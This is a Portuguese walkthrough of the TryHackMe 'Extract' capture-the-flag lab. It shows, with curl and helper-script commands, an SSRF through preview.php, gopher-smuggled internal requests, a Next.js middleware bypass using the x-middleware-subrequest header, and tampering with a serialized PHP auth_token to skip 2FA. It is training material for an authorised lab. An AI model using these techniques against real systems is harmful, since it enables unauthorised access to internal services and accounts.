# Extract

Sala: [Extract](https://tryhackme.com/room/extract) · Categoria: Challenge · Dificuldade: Hard

## Preparação e reconhecimento

Inicie somente a **Lab Machine** e conecte a Kali local à VPN do TryHackMe. Substitua `IP` pelo endereço mostrado na sala. Uma varredura inicial identifica SSH na porta 22 e Apache na 80:

```bash
IP='<IP_DA_LAB_MACHINE>'
nmap -sC -sV -p22,80 "$IP"
curl -i "http://$IP/"
```

A página TryBookMe chama `preview.php?url=` para carregar documentos. Teste essa entrada com um serviço que só escuta na própria máquina do laboratório:

```bash
curl -G "http://$IP/preview.php" \
  --data-urlencode 'url=http://127.0.0.1:10000/'
```

A resposta mostra uma aplicação Next.js interna. A navegação direta a `http://IP/management/` retorna `403`, enquanto a mesma rota acessada pela prévia com `http://127.0.0.1:80/management/` mostra um formulário de login. Esses dois comportamentos confirmam que o servidor faz a requisição em nosso lugar e que o acesso ao painel depende da origem.

O [script auxiliar](scripts/extract_ssrf.py) monta requisições HTTP completas em uma URL `gopher://`, as entrega ao `preview.php` e imprime a resposta do serviço interno. Ele aceita porta, caminho e cabeçalhos por argumento. Instale `requests` na Kali se necessário.

## Tarefa 1, pergunta 1 - What is the first flag?

O link `/customapi` da aplicação interna parece autorizado somente para o próprio serviço. Um GET comum pela prévia devolve a página de aviso. Envie então uma requisição HTTP bruta com o cabeçalho `x-middleware-subrequest`, repetindo `middleware` cinco vezes. A codificação da URL gopher é feita pelo script; não é preciso digitar quebras de linha nem escapes à mão:

```bash
python3 scripts/extract_ssrf.py "$IP" 10000 /customapi \
  --header 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
```

Na resposta HTML, procure `First flag is`. A mesma página revela o usuário e a senha da bibliotecária, necessários para a próxima pergunta. Guarde a senha apenas durante o exercício.

Resposta: `THM{363...}`

## Tarefa 1, pergunta 2 - What is the second flag?

Acesse a área administrativa pelo loopback. O formulário confirma os nomes dos campos `username` e `password`:

```bash
curl -G "http://$IP/preview.php" \
  --data-urlencode 'url=http://127.0.0.1:80/management/'
```

Faça login usando o usuário encontrado na primeira etapa. O script pede a senha sem exibi-la no terminal e codifica os campos do formulário. A resposta `302 Found` contém os cookies `PHPSESSID` e `auth_token`:

```bash
python3 scripts/extract_ssrf.py "$IP" 80 /management/ \
  --form-user '<USUARIO_ENCONTRADO>'
```

Examine o `auth_token` retornado: ele contém um objeto PHP serializado e codificado para URL, com a propriedade `validated` em `b%3A0%3B` (`false`). Preserve todo o restante do token e troque somente esse trecho por `b%3A1%3B` (`true`). Envie os cookies da mesma sessão ao endereço de 2FA pelo mesmo canal interno:

```bash
python3 scripts/extract_ssrf.py "$IP" 80 /management/2fa.php \
  --header 'Cookie: PHPSESSID=<SESSAO_DO_LOGIN>; auth_token=<TOKEN_COM_b%3A1%3B>'
```

Leia a segunda flag na página de confirmação. Confira as duas respostas na sala e encerre a Lab Machine.

Resposta: `THM{804...}`

## Arquivos auxiliares

| Arquivo | Uso |
| --- | --- |
| [extract_ssrf.py](scripts/extract_ssrf.py) | Constrói GET e POST internos via SSRF/gopher; inclui cabeçalhos personalizados e login com senha digitada sem eco. |
